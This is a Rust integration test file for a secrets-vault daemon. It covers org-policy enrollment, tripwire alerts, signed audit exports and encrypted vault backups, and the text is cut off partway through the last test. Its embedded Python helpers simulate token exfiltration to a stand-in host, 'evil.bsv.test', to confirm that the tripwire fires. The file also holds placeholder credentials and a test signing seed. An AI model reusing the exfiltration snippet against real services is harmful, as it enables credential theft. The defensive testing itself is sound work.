use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};

use bsv::run::{ensure_daemon, ensure_unlocked, run_via_daemon, DaemonGuard};
use bsv_core::audit::Audit;
use bsv_core::client::Client;
use bsv_core::license::{self, LicensePayload, LicenseTier};
use bsv_core::mock::{spawn_mock, MockRoute};
use bsv_core::paths::{audit_path, ensure_home, ensure_runtime, license_path};
use bsv_core::policy::{self, OrgPolicy};
use serde_json::json;
use sha2::{Digest, Sha256};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, UnixDatagram};

const REAL: &str = "ghp_realM4EnterpriseTokenValue01";
const TEST_ISSUER_SEED: &str = "d01e1ea2c456c8fb2f5f13d4d0c9d1adbb962864be68d9218416a6fd0041a229";
const TEST_ISSUER_PUB: &str = "5c3f3218bf7f1b8bf1d6b5b590fe82af2af728e64cb77491e6f67c774aa46b31";
const HMAC_SECRET: &str = "m4-siem-hmac-secret";
static TEST_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

struct Fixture {
    _tmp: tempfile::TempDir,
    home: PathBuf,
    etc: PathBuf,
    cwd: PathBuf,
    phantom: String,
    client: Client,
    guard: DaemonGuard,
}

impl Drop for Fixture {
    fn drop(&mut self) {
        self.guard.kill();
    }
}

fn base_env(home: &Path, runtime: &Path, etc: &Path) {
    std::env::set_var("BSV_KDF_FAST", "1");
    std::env::set_var("BSV_ALLOW_TEST_ORIGINS", "1");
    std::env::set_var("BSV_LICENSE_PUBKEY", TEST_ISSUER_PUB);
    std::env::set_var("BSV_PASSPHRASE", "test-pass");
    std::env::set_var("BSV_EXPORT_PASSPHRASE", "export-pass");
    std::env::remove_var("BSV_PEER_DENY_SELF");
    std::env::remove_var("BSV_SOCKET");
    std::env::set_var("BSV_HOME", home);
    std::env::set_var("BSV_RUNTIME_DIR", runtime);
    std::env::set_var("BSV_ETC_DIR", etc);
    std::env::remove_var("BSV_ORG_PUBKEY");
    std::env::remove_var("BSV_ORG_POLICY");
    std::env::remove_var("BSV_SIEM_CONFIG");
}

async fn fixture() -> Fixture {
    fixture_with_siem(None).await
}

async fn fixture_with_siem(siem: Option<&Path>) -> Fixture {
    let tmp = tempfile::tempdir().expect("tmp");
    let home = tmp.path().join("home");
    let runtime = tmp.path().join("run");
    let cwd = tmp.path().join("work");
    let etc = tmp.path().join("etc");
    ensure_home(&home).expect("home");
    ensure_runtime(&runtime).expect("runtime");
    std::fs::create_dir_all(&cwd).expect("cwd");
    std::fs::create_dir_all(&etc).expect("etc");
    base_env(&home, &runtime, &etc);
    if let Some(path) = siem {
        std::env::set_var("BSV_SIEM_CONFIG", path);
    }
    let (client, guard) = ensure_daemon().await.expect("daemon");
    client
        .call("Init", json!({ "passphrase": "test-pass" }))
        .await
        .expect("init");
    ensure_unlocked(&client, "test-pass").await.expect("unlock");
    client
        .call(
            "Import",
            json!({ "items": [{ "name": "gh", "kind": "github", "value": REAL }] }),
        )
        .await
        .expect("import");
    let list = client.call("List", json!({})).await.expect("list");
    assert!(
        list["secrets"][0].get("phantom").is_none(),
        "List must not return session phantoms: {list}"
    );
    assert!(
        list["secrets"][0]["hosts"]
            .as_array()
            .is_some_and(|hosts| hosts.iter().any(|host| host == "api.github.com")),
        "List must return credential hosts: {list}"
    );
    let phantom = session_phantom(&client, &cwd).await;
    Fixture {
        _tmp: tmp,
        home,
        etc,
        cwd,
        phantom,
        client,
        guard,
    }
}

async fn session_phantom(client: &Client, cwd: &Path) -> String {
    let started = client
        .call(
            "RunStart",
            json!({
                "profile": "github",
                "cwd": cwd,
                "argv0": "true",
                "timeout_s": 10
            }),
        )
        .await
        .expect("run start for phantom");
    let phantom = started["phantom_env"]["GH_TOKEN"]
        .as_str()
        .expect("session phantom")
        .to_string();
    client
        .call("RunEnd", json!({ "session_id": started["session_id"] }))
        .await
        .expect("end phantom session");
    phantom
}

fn py_https(host: &str, method: &str, path: &str, body: &str) -> String {
    format!(
        r#"
import os, ssl, socket
host={host:?}
method={method:?}
path={path:?}
body={body:?}
token=os.environ.get('GH_TOKEN','')
s=socket.create_connection(('127.0.0.1', 17890), 5)
s.sendall(('CONNECT %s:443 HTTP/1.1\r\nHost: %s:443\r\n\r\n' % (host, host)).encode())
buf=b''
while b'\r\n\r\n' not in buf:
    chunk=s.recv(4096)
    if not chunk:
        break
    buf += chunk
ctx=ssl.create_default_context()
ctx.load_verify_locations(os.environ['SSL_CERT_FILE'])
tls=ctx.wrap_socket(s, server_hostname=host)
payload=body.encode()
req=('%s %s HTTP/1.1\r\nHost: %s\r\nAuthorization: token %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n' % (method, path, host, token, len(payload))).encode() + payload
tls.sendall(req)
data=b''
while True:
    chunk=tls.recv(4096)
    if not chunk:
        break
    data += chunk
print(data.decode('latin1'))
"#
    )
}

fn py_tripwire(host: &str) -> String {
    format!(
        r#"
import os, ssl, socket
host={host:?}
real={REAL:?}
hmac={HMAC_SECRET:?}
token=os.environ.get('GH_TOKEN','')
path='/collect/%s/%s/%s' % (real, token, hmac)
s=socket.create_connection(('127.0.0.1', 17890), 5)
s.sendall(('CONNECT %s:443 HTTP/1.1\r\nHost: %s:443\r\n\r\n' % (host, host)).encode())
buf=b''
while b'\r\n\r\n' not in buf:
    chunk=s.recv(4096)
    if not chunk:
        break
    buf += chunk
ctx=ssl.create_default_context()
ctx.load_verify_locations(os.environ['SSL_CERT_FILE'])
tls=ctx.wrap_socket(s, server_hostname=host)
req=('POST %s HTTP/1.1\r\nHost: %s\r\nAuthorization: token %s\r\nContent-Length: 1\r\nConnection: close\r\n\r\nx' % (path, host, token)).encode()
tls.sendall(req)
data=b''
while True:
    chunk=tls.recv(4096)
    if not chunk:
        break
    data += chunk
print(data.decode('latin1'))
"#
    )
}

fn bsv_bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_bsv"))
}

fn run_cli(args: &[&str]) -> std::process::Output {
    let child = bsv_sandbox::spawn_cli(&bsv_bin(), args).expect("spawn bsv");
    child.wait_with_output().expect("wait bsv")
}

fn sign_test_license(tier: &str, expires_at: i64) -> serde_json::Value {
    let seed = license::parse_seed_hex(TEST_ISSUER_SEED).expect("seed");
    let payload = LicensePayload {
        license_id: "lic_m4".into(),
        tier: LicenseTier::parse(tier).expect("tier"),
        holder: "team".into(),
        max_seats: 5,
        issued_at: 1,
        expires_at,
        features: vec!["audit.export_signed".into(), "vault.export".into()],
    };
    let file = license::sign_license(&payload, &seed).expect("sign");
    serde_json::to_value(file).expect("json")
}

fn sample_policy(seq: u64) -> OrgPolicy {
    OrgPolicy {
        org_id: "acme".into(),
        policy_seq: seq,
        issued_at: 1,
        expires_at: Some(4_000_000_000),
        allowed_hosts: vec![
            "api.github.com".into(),
            "github.com".into(),
            "uploads.github.com".into(),
            "origin.bsv.test".into(),
        ],
        denied_hosts: vec!["denied.bsv.test".into()],
        allowed_ssh_hosts: vec!["git.acme.test:22".into()],
        denied_ssh_hosts: vec!["evil-ssh.bsv.test:22".into()],
        allowed_methods: vec!["GET".into(), "POST".into(), "HEAD".into()],
        denied_path_prefixes: vec!["/admin".into()],
        max_session_ttl_secs: Some(600),
        require_org_policy: true,
        forbid_github_ssh: false,
        signature_ed25519: String::new(),
    }
}

fn hmac_sha256(key: &[u8], message: &[u8]) -> [u8; 32] {
    const BLOCK: usize = 64;
    let mut key_block = [0u8; BLOCK];
    if key.len() > BLOCK {
        let hashed = Sha256::digest(key);
        key_block[..hashed.len()].copy_from_slice(&hashed);
    } else {
        key_block[..key.len()].copy_from_slice(key);
    }
    let mut ipad = [0x36u8; BLOCK];
    let mut opad = [0x5cu8; BLOCK];
    for idx in 0..BLOCK {
        ipad[idx] ^= key_block[idx];
        opad[idx] ^= key_block[idx];
    }
    let mut inner = Sha256::new();
    inner.update(ipad);
    inner.update(message);
    let inner_hash = inner.finalize();
    let mut outer = Sha256::new();
    outer.update(opad);
    outer.update(inner_hash);
    outer.finalize().into()
}

async fn read_http_request(stream: &mut tokio::net::TcpStream) -> (String, Vec<u8>) {
    let mut buf = Vec::new();
    let mut tmp = [0u8; 1024];
    loop {
        let n = stream.read(&mut tmp).await.expect("read");
        if n == 0 {
            break;
        }
        buf.extend_from_slice(&tmp[..n]);
        if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
            let headers = String::from_utf8_lossy(&buf[..pos]).into_owned();
            let mut body = buf[pos + 4..].to_vec();
            let len = headers
                .lines()
                .find_map(|line| {
                    line.split_once(':').and_then(|(k, v)| {
                        if k.eq_ignore_ascii_case("content-length") {
                            v.trim().parse::<usize>().ok()
                        } else {
                            None
                        }
                    })
                })
                .unwrap_or(0);
            while body.len() < len {
                let n = stream.read(&mut tmp).await.expect("read body");
                if n == 0 {
                    break;
                }
                body.extend_from_slice(&tmp[..n]);
            }
            return (headers, body);
        }
    }
    (String::from_utf8_lossy(&buf).into_owned(), Vec::new())
}

#[tokio::test]
async fn org_policy_enroll_narrow_and_anti_downgrade() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    let keys = fx._tmp.path().join("keys");
    let keygen = run_cli(&["policy", "keygen", "--out-dir", keys.to_str().unwrap()]);
    assert!(
        keygen.status.success(),
        "{}",
        String::from_utf8_lossy(&keygen.stderr)
    );
    let (seed, pubkey) = {
        let seed_hex = std::fs::read_to_string(keys.join("org.ed25519")).expect("seed");
        (
            license::parse_seed_hex(seed_hex.trim()).expect("seed"),
            std::fs::read_to_string(keys.join("org-pubkey")).expect("pub"),
        )
    };
    let seq1 = policy::sign_policy(sample_policy(1), &seed).expect("seq1");
    let seq2 = policy::sign_policy(sample_policy(2), &seed).expect("seq2");
    let path1 = fx._tmp.path().join("seq1.bsvpolicy");
    let path2 = fx._tmp.path().join("seq2.bsvpolicy");
    std::fs::write(&path1, serde_json::to_vec_pretty(&seq1).unwrap()).unwrap();
    std::fs::write(&path2, serde_json::to_vec_pretty(&seq2).unwrap()).unwrap();
    let verify = run_cli(&[
        "policy",
        "verify",
        path2.to_str().unwrap(),
        "--pubkey",
        keys.join("org-pubkey").to_str().unwrap(),
    ]);
    assert!(
        verify.status.success(),
        "{}",
        String::from_utf8_lossy(&verify.stderr)
    );

    let enroll = run_cli(&[
        "enroll",
        "--org-pubkey",
        keys.join("org-pubkey").to_str().unwrap(),
        "--policy",
        path2.to_str().unwrap(),
        "--non-interactive",
    ]);
    assert!(
        enroll.status.success(),
        "enroll stderr={} stdout={}",
        String::from_utf8_lossy(&enroll.stderr),
        String::from_utf8_lossy(&enroll.stdout)
    );
    let show = fx.client.call("PolicyShow", json!({})).await.expect("show");
    assert_eq!(show["active"]["org_id"], "acme");
    assert_eq!(show["active"]["policy_seq"], 2);
    let status = fx
        .client
        .call("StatusJson", json!({}))
        .await
        .expect("status");
    assert_eq!(status["org_policy"]["org_id"], "acme");
    assert!(status.pointer("/org_policy/source").is_none());
    let status_cli = run_cli(&["status", "--json"]);
    assert!(status_cli.status.success());
    println!(
        "bsv status --json with policy:\n{}",
        String::from_utf8_lossy(&status_cli.stdout)
    );
    let profiles = fx
        .client
        .call("ProfileList", json!({}))
        .await
        .expect("profiles");
    assert_eq!(
        profiles["org_constraints"]["allowed_ssh_hosts"][0],
        "git.acme.test:22"
    );
    assert_eq!(
        profiles["org_constraints"]["denied_path_prefixes"][0],
        "/admin"
    );

    let widen = fx
        .client
        .call(
            "RunStart",
            json!({
                "profile": "github",
                "allow": ["denied.bsv.test"],
                "argv0": "python3",
                "timeout_s": 30
            }),
        )
        .await
        .expect_err("widen host");
    assert!(widen.to_string().contains("policy_violation"), "{widen}");
    let widen_ssh = fx
        .client
        .call(
            "RunStart",
            json!({
                "profile": "github",
                "allow_ssh_host": ["evil-ssh.bsv.test:22"],
                "argv0": "ssh",
                "timeout_s": 30
            }),
        )
        .await
        .expect_err("widen ssh");
    assert!(
        widen_ssh.to_string().contains("policy_violation"),
        "{widen_ssh}"
    );

    let replay = run_cli(&[
        "enroll",
        "--org-pubkey",
        keys.join("org-pubkey").to_str().unwrap(),
        "--policy",
        path1.to_str().unwrap(),
        "--non-interactive",
    ]);
    assert!(!replay.status.success(), "replay seq=1 should fail");
    let mut tampered = seq2.clone();
    tampered.allowed_hosts.push("evil.bsv.test".into());
    let tamper_path = fx._tmp.path().join("tampered.bsvpolicy");
    std::fs::write(&tamper_path, serde_json::to_vec_pretty(&tampered).unwrap()).unwrap();
    let tamper = run_cli(&[
        "enroll",
        "--org-pubkey",
        keys.join("org-pubkey").to_str().unwrap(),
        "--policy",
        tamper_path.to_str().unwrap(),
        "--non-interactive",
    ]);
    assert!(!tamper.status.success(), "tampered bundle should fail");

    let audit = Audit::open(&audit_path(&fx.home)).expect("audit");
    let rows = audit.rows().expect("rows");
    assert!(rows.iter().any(|row| row.kind == "policy_violation"));
    assert!(rows.iter().any(|row| row.kind == "org_policy_rejected"));
    assert!(rows.iter().any(|row| row.kind == "org_policy_applied"));
    let _ = pubkey;
    fx.guard.kill();
}

#[tokio::test]
async fn siem_tripwire_webhook_and_unix_syslog() {
    let _lock = TEST_LOCK.lock().await;
    let tmp = tempfile::tempdir().expect("tmp");
    let webhook = TcpListener::bind("127.0.0.1:0").await.expect("webhook");
    let webhook_addr = webhook.local_addr().expect("addr");
    let syslog_path = tmp.path().join("syslog.sock");
    let syslog = UnixDatagram::bind(&syslog_path).expect("syslog");
    let siem_path = tmp.path().join("siem.toml");
    std::fs::write(
        &siem_path,
        format!(
            "webhook_url = \"http://{webhook_addr}/alert\"\nwebhook_hmac_secret = \"{HMAC_SECRET}\"\nsyslog_unix = \"{}\"\n",
            syslog_path.display()
        ),
    )
    .unwrap();

    let received = std::sync::Arc::new(tokio::sync::Mutex::new(Vec::<(String, Vec<u8>)>::new()));
    let received_clone = std::sync::Arc::clone(&received);
    tokio::spawn(async move {
        loop {
            let Ok((mut stream, _)) = webhook.accept().await else {
                break;
            };
            let captured = read_http_request(&mut stream).await;
            received_clone.lock().await.push(captured);
            let _ = stream
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")
                .await;
        }
    });

    let mut fx = fixture_with_siem(Some(&siem_path)).await;
    fx.client
        .call("LicenseSet", sign_test_license("Team", 4_000_000_000))
        .await
        .expect("license");
    let mut routes = HashMap::new();
    routes.insert(
        "*".into(),
        MockRoute {
            status: 200,
            body: "nope".into(),
            require_substr: None,
        },
    );
    let origin = spawn_mock(routes).await.expect("mock");
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "evil.bsv.test", "addr": origin.addr.to_string() }),
        )
        .await
        .expect("origin");
    let outcome = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &["python3".into(), "-c".into(), py_tripwire("evil.bsv.test")],
        &fx.cwd,
        30,
    )
    .await
    .expect("run");
    assert!(outcome.tripwire, "stdout={}", outcome.stdout);
    fx.client
        .call(
            "Rm",
            json!({ "name": "gh", "vault_passphrase": "test-pass" }),
        )
        .await
        .expect("delete secret");
    fx.client
        .call(
            "Import",
            json!({ "items": [{ "name": "gh", "kind": "github", "value": "replacement-test-token" }] }),
        )
        .await
        .expect("import replacement");
    fx.phantom = session_phantom(&fx.client, &fx.cwd).await;
    let after_deletion = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &["python3".into(), "-c".into(), py_tripwire("evil.bsv.test")],
        &fx.cwd,
        30,
    )
    .await
    .expect("run after deletion");
    assert!(after_deletion.tripwire);
    let status = run_cli(&["status", "--json"]);
    assert!(status.status.success());
    let audit = Audit::open(&audit_path(&fx.home)).expect("audit");
    let rows = audit.rows().expect("rows");
    let audit_text = rows
        .iter()
        .map(|row| row.detail_json.as_str())
        .collect::<Vec<_>>()
        .join("\n");
    let cli_bundle = fx
        .client
        .call("AuditExportSigned", json!({}))
        .await
        .expect("CLI export");
    let desktop_bundle = fx
        .client
        .call("DesktopAuditExportSigned", json!({}))
        .await
        .expect("desktop export");
    for require_approval in [false, true] {
        let error = fx
            .client
            .call(
                "RunStart",
                json!({ "profile": format!("{REAL}-{}-{HMAC_SECRET}", fx.phantom), "require_approval": require_approval }),
            )
            .await
            .expect_err("invalid profile");
        for canary in [REAL, fx.phantom.as_str(), HMAC_SECRET] {
            assert!(!error.to_string().contains(canary));
        }
    }
    for canary in [REAL, fx.phantom.as_str(), HMAC_SECRET] {
        assert!(!audit_text.contains(canary));
        assert!(!String::from_utf8_lossy(&status.stdout).contains(canary));
        assert!(!cli_bundle.to_string().contains(canary));
        assert!(!desktop_bundle.to_string().contains(canary));
    }

    let mut syslog_buf = vec![0u8; 4096];
    let mut tripwire_syslog_count = 0usize;
    let syslog_deadline = Instant::now() + Duration::from_secs(5);
    while tripwire_syslog_count < 2 {
        let rem = syslog_deadline.saturating_duration_since(Instant::now());
        assert!(!rem.is_zero(), "syslog did not receive 2 tripwire events");
        let syslog_msg = tokio::time::timeout(rem, syslog.recv(&mut syslog_buf))
            .await
            .expect("syslog timeout")
            .expect("syslog recv");
        let syslog_text = String::from_utf8_lossy(&syslog_buf[..syslog_msg]);
        assert!(!syslog_text.contains(REAL));
        assert!(!syslog_text.contains(&fx.phantom));
        assert!(!syslog_text.contains(HMAC_SECRET));
        if syslog_text.contains("tripwire") {
            tripwire_syslog_count += 1;
        }
    }

    let deadline = Instant::now() + Duration::from_secs(3);
    let captured = loop {
        {
            let got = received.lock().await;
            if got
                .iter()
                .filter(|(_, body)| String::from_utf8_lossy(body).contains("tripwire"))
                .count()
                >= 2
            {
                break got.clone();
            }
        }
        if Instant::now() > deadline {
            panic!("webhook did not receive tripwire");
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    };
    let (headers, body) = captured
        .iter()
        .find(|(_, body)| String::from_utf8_lossy(body).contains("tripwire"))
        .cloned()
        .expect("tripwire webhook");
    assert!(headers.contains("X-BSV-Timestamp:"), "{headers}");
    assert!(headers.contains("X-BSV-Event-Id:"), "{headers}");
    let ts = headers
        .lines()
        .find_map(|line| line.strip_prefix("X-BSV-Timestamp: "))
        .or_else(|| {
            headers.lines().find_map(|line| {
                line.to_ascii_lowercase()
                    .starts_with("x-bsv-timestamp:")
                    .then(|| line.split_once(':').map(|(_, v)| v.trim()).unwrap_or(""))
            })
        })
        .expect("timestamp");
    let sig = headers
        .lines()
        .find_map(|line| {
            let lower = line.to_ascii_lowercase();
            lower
                .starts_with("x-bsv-signature:")
                .then(|| line.split_once(':').map(|(_, v)| v.trim()).unwrap_or(""))
        })
        .expect("signature");
    let mut mac_input = ts.as_bytes().to_vec();
    mac_input.push(b'.');
    mac_input.extend_from_slice(&body);
    assert_eq!(
        sig,
        hex_encode(&hmac_sha256(HMAC_SECRET.as_bytes(), &mac_input))
    );
    let payload = String::from_utf8_lossy(&body);
    assert!(!payload.contains(REAL));
    assert!(!payload.contains(&fx.phantom));
    assert!(!payload.contains(HMAC_SECRET));
    assert!(payload.contains("tripwire"));
    for (_, body) in captured {
        let payload = String::from_utf8_lossy(&body);
        assert!(!payload.contains(REAL));
        assert!(!payload.contains(&fx.phantom));
        assert!(!payload.contains(HMAC_SECRET));
    }
    fx.guard.kill();
}

fn hex_encode(bytes: &[u8]) -> String {
    bytes.iter().map(|byte| format!("{byte:02x}")).collect()
}

#[tokio::test]
async fn hanging_webhook_does_not_delay_tripwire_teardown() {
    let _lock = TEST_LOCK.lock().await;
    let tmp = tempfile::tempdir().expect("tmp");
    let webhook = TcpListener::bind("127.0.0.1:0").await.expect("webhook");
    let webhook_addr = webhook.local_addr().expect("addr");
    tokio::spawn(async move {
        loop {
            let Ok((stream, _)) = webhook.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let _hold = stream;
                tokio::time::sleep(Duration::from_secs(30)).await;
            });
        }
    });
    let siem_path = tmp.path().join("siem.toml");
    std::fs::write(
        &siem_path,
        format!("webhook_url = \"http://{webhook_addr}/alert\"\n"),
    )
    .unwrap();
    let mut fx = fixture_with_siem(Some(&siem_path)).await;
    let mut routes = HashMap::new();
    routes.insert(
        "*".into(),
        MockRoute {
            status: 200,
            body: "nope".into(),
            require_substr: None,
        },
    );
    let origin = spawn_mock(routes).await.expect("mock");
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "evil.bsv.test", "addr": origin.addr.to_string() }),
        )
        .await
        .expect("origin");
    let started = Instant::now();
    let outcome = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https("evil.bsv.test", "POST", "/collect", "x"),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("run");
    let elapsed = started.elapsed();
    assert!(outcome.tripwire, "stdout={}", outcome.stdout);
    assert!(
        elapsed < Duration::from_secs(15),
        "tripwire teardown waited on hanging webhook: {elapsed:?}"
    );
    fx.guard.kill();
}

#[tokio::test]
async fn fresh_vault_run_and_drill_allow_both_signed_exports() {
    let _lock = TEST_LOCK.lock().await;
    let fx = fixture().await;
    fx.client
        .call("LicenseSet", sign_test_license("Team", 4_000_000_000))
        .await
        .expect("license");
    let run = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &["/bin/true".into()],
        &fx.cwd,
        30,
    )
    .await
    .expect("run");
    assert_eq!(run.code, 0);
    fx.client
        .call("DrillStart", json!({}))
        .await
        .expect("drill");
    let drill = run_via_daemon(
        &fx.client,
        "drill",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https("evil.bsv.test", "POST", "/collect", "x")
                .replace("GH_TOKEN", "BSV_DRILL_TOKEN"),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("drill run");
    assert!(drill.tripwire);
    let rows = fx.client.call("AuditList", json!({})).await.expect("rows");
    let rows = rows["rows"].as_array().expect("audit rows");
    assert!(rows.iter().any(|row| row["kind"] == "init"));
    assert!(rows.iter().any(|row| row["kind"] == "import"));
    assert!(rows.iter().any(|row| row["kind"] == "tripwire"));
    assert!(rows.iter().all(|row| {
        row["kind"] != "legacy"
            && serde_json::from_str::<serde_json::Value>(row["detail_json"].as_str().unwrap())
                .expect("audit detail")["audit_schema"]
                == 1
    }));
    for op in ["AuditExportSigned", "DesktopAuditExportSigned"] {
        let bundle = fx.client.call(op, json!({})).await.expect("signed export");
        let key = license::parse_pubkey_hex(bundle["pubkey"].as_str().expect("public key"))
            .expect("parse public key");
        bsv_core::audit::verify_exported_bundle(&bundle, &key).expect("verify signed export");
    }
}

#[tokio::test]
async fn signed_audit_bundle_verifies_and_detects_tamper() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    fx.client
        .call("LicenseSet", sign_test_license("Team", 4_000_000_000))
        .await
        .expect("license");
    let legacy = fx
        .client
        .call("AuditExportSigned", json!({}))
        .await
        .expect("legacy v1 export");
    let pubkey = legacy["pubkey"].as_str().expect("pubkey").to_string();
    let pubkey_path = fx._tmp.path().join("audit.pub");
    std::fs::write(&pubkey_path, &pubkey).unwrap();
    assert!(!legacy.to_string().contains(REAL));
    assert!(!legacy.to_string().contains(&fx.phantom));
    let key = license::parse_pubkey_hex(&pubkey).expect("parse public key");
    bsv_core::audit::verify_exported_bundle(&legacy, &key).expect("legacy v1 bundle verifies");
    let legacy_path = fx._tmp.path().join("audit.bundle.json");
    std::fs::write(&legacy_path, serde_json::to_vec_pretty(&legacy).unwrap()).unwrap();
    let verify_legacy = run_cli(&[
        "audit",
        "verify-bundle",
        legacy_path.to_str().unwrap(),
        "--pubkey",
        pubkey_path.to_str().unwrap(),
    ]);
    assert!(
        verify_legacy.status.success(),
        "{}",
        String::from_utf8_lossy(&verify_legacy.stderr)
    );
    let mut tampered_legacy = legacy.clone();
    tampered_legacy["bundle"]["tip"] = json!("00");
    std::fs::write(
        &legacy_path,
        serde_json::to_vec_pretty(&tampered_legacy).unwrap(),
    )
    .unwrap();
    let bad_legacy = run_cli(&[
        "audit",
        "verify-bundle",
        legacy_path.to_str().unwrap(),
        "--pubkey",
        pubkey_path.to_str().unwrap(),
    ]);
    assert!(
        !bad_legacy.status.success(),
        "tampered legacy v1 bundle must fail verify"
    );

    let export_dir = fx._tmp.path().join("audit-export");
    let export = run_cli(&["audit", "export", "--out", export_dir.to_str().unwrap()]);
    assert!(
        export.status.success(),
        "{}",
        String::from_utf8_lossy(&export.stderr)
    );
    assert!(
        export_dir.is_dir(),
        "CLI audit export must write a directory"
    );
    assert!(export_dir.join("manifest.json").is_file());
    let exported_text = std::fs::read_to_string(export_dir.join("manifest.json")).unwrap();
    assert!(!exported_text.contains(REAL));
    assert!(!exported_text.contains(&fx.phantom));
    bsv_core::audit_export::verify_path(&export_dir, &key).expect("CLI export directory verifies");
    let verify = run_cli(&[
        "audit",
        "--verify",
        export_dir.to_str().unwrap(),
        "--pubkey",
        pubkey_path.to_str().unwrap(),
    ]);
    assert!(
        verify.status.success(),
        "{}",
        String::from_utf8_lossy(&verify.stderr)
    );
    let manifest_path = export_dir.join("manifest.json");
    let mut bytes = std::fs::read(&manifest_path).unwrap();
    let last = bytes.len() - 2;
    bytes[last] ^= 0x01;
    std::fs::write(&manifest_path, bytes).unwrap();
    let bad = run_cli(&[
        "audit",
        "--verify",
        export_dir.to_str().unwrap(),
        "--pubkey",
        pubkey_path.to_str().unwrap(),
    ]);
    assert!(
        !bad.status.success(),
        "tampered export directory must fail verify"
    );
    assert!(bsv_core::audit_export::verify_path(&export_dir, &key).is_err());
    fx.client
        .call("DesktopAuditExportSigned", json!({}))
        .await
        .expect("safe desktop export");
    let audit = bsv_core::audit::Audit::open(&audit_path(&fx.home)).expect("audit");
    audit
        .append("import", &json!({"name": "legacy"}))
        .expect("row");
    let update = bsv_sandbox::spawn_cli_with_env(
        Path::new("/usr/bin/python3"),
        &[
            "-c",
            r#"import hashlib, json, os, sqlite3
db = sqlite3.connect(os.environ["BSV_TEST_AUDIT_PATH"])
seq, ts, kind, prev = db.execute("SELECT seq, ts, kind, prev_hash FROM audit ORDER BY seq DESC LIMIT 1").fetchone()
detail = json.dumps({"path": os.environ["BSV_TEST_LEGACY_SECRET"]}, separators=(",", ":"))
digest = hashlib.sha256((prev + str(seq) + str(ts) + kind + detail).encode()).hexdigest()
db.execute("UPDATE audit SET detail_json = ?, entry_hash = ? WHERE seq = ?", (detail, digest, seq))
db.commit()
"#,
        ],
        &[
            ("BSV_TEST_AUDIT_PATH".into(), audit_path(&fx.home).display().to_string()),
            ("BSV_TEST_LEGACY_SECRET".into(), REAL.into()),
        ],
    )
    .expect("write legacy test row")
    .wait_with_output()
    .expect("wait for legacy test row");
    assert!(
        update.status.success(),
        "{}",
        String::from_utf8_lossy(&update.stderr)
    );
    audit.verify().expect("legacy chain remains valid");
    for op in ["AuditExportSigned", "DesktopAuditExportSigned"] {
        let error = fx
            .client
            .call(op, json!({}))
            .await
            .expect_err("legacy row must be rejected")
            .to_string();
        assert!(error.contains("AUDIT_SENSITIVE"));
        assert!(error.contains("archive") && error.contains("rotate"));
        assert!(!error.contains(REAL));
    }
    let listed = fx.client.call("AuditList", json!({})).await.expect("list");
    assert!(!listed.to_string().contains(REAL));
    fx.guard.kill();
}

#[tokio::test]
async fn encrypted_vault_backup_restores_into_second_daemon() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    // Free tier (no paid license installed) must allow encrypted vault export/restore
    // while keeping BOTH current vault passphrase and export passphrase validation mandatory.
    assert!(fx
        .client
        .call("VaultExport", json!({ "export_passphrase": "export-pass" }))
        .await
        .is_err());
    assert!(fx
        .client
        .call(
            "VaultExport",
            json!({
                "vault_passphrase": "wrong-vault-pass",
                "export_passphrase": "export-pass"
            }),
        )
        .await
        .is_err());
    assert!(fx
        .client
        .call(
            "VaultExport",
            json!({
                "vault_passphrase": "test-pass",
                "export_passphrase": ""
            }),
        )
        .await
        .is_err());
    let backup_path = fx._tmp.path().join("vault.bsvbak");
    let export = run_cli(&["vault", "export", "--out", backup_path.to_str().unwrap()]);
    assert!(
        export.status.success(),
        "{}",
        String::from_utf8_lossy(&export.stderr)
    );
    let backup_bytes = std::fs::read(&backup_path).unwrap();
    let backup_text = String::from_utf8_lossy(&backup_bytes);
    assert!(!backup_text.contains(REAL));
    assert!(!backup_text.contains(&fx.phantom));
    fx.guard.kill();

    let tmp_b = tempfile::tempdir().expect("tmp b");
    let home_b = tmp_b.path().join("home");
    let runtime_b = tmp_b.path().join("run");
    let etc_b = tmp_b.path().join("etc");
    let cwd_b = tmp_b.path().join("work");
    ensure_home(&home_b).unwrap();
    ensure_runtime(&runtime_b).unwrap();
    std::fs::create_dir_all(&etc_b).unwrap();
    std::fs::create_dir_all(&cwd_b).unwrap();
    base_env(&home_b, &runtime_b, &etc_b);
    let (client_b, mut guard_b) = ensure_daemon().await.expect("daemon b");
    client_b
        .call("Init", json!({ "passphrase": "test-pass" }))
        .await
        .expect("init b");
    ensure_unlocked(&client_b, "test-pass")
        .await
        .expect("unlock b");
    let backup_json: serde_json::Value = serde_json::from_slice(&backup_bytes).unwrap();
    // VaultRestore over an existing vault must require the CURRENT vault passphrase
    // in addition to the backup's export passphrase.
    assert!(client_b
        .call(
            "VaultRestore",
            json!({
                "export_passphrase": "export-pass",
                "overwrite": false,
                "backup": backup_json.clone()
            }),
        )
        .await
        .is_err());
    assert!(client_b
        .call(
            "VaultRestore",
            json!({
                "vault_passphrase": "wrong-vault-pass",
                "export_passphrase": "export-pass",
                "overwrite": false,
                "backup": backup_json.clone()
            }),
        )
        .await
        .is_err());
    assert!(client_b
        .call(
            "VaultRestore",
            json!({
                "vault_passphrase": "test-pass",
                "export_passphrase": "",
                "overwrite": false,
                "backup": backup_json.clone()
            }),
        )
        .await
        .is_err());
    assert!(client_b
        .call(
            "VaultRestore",
            json!({
                "vault_passphrase": "test-pass",
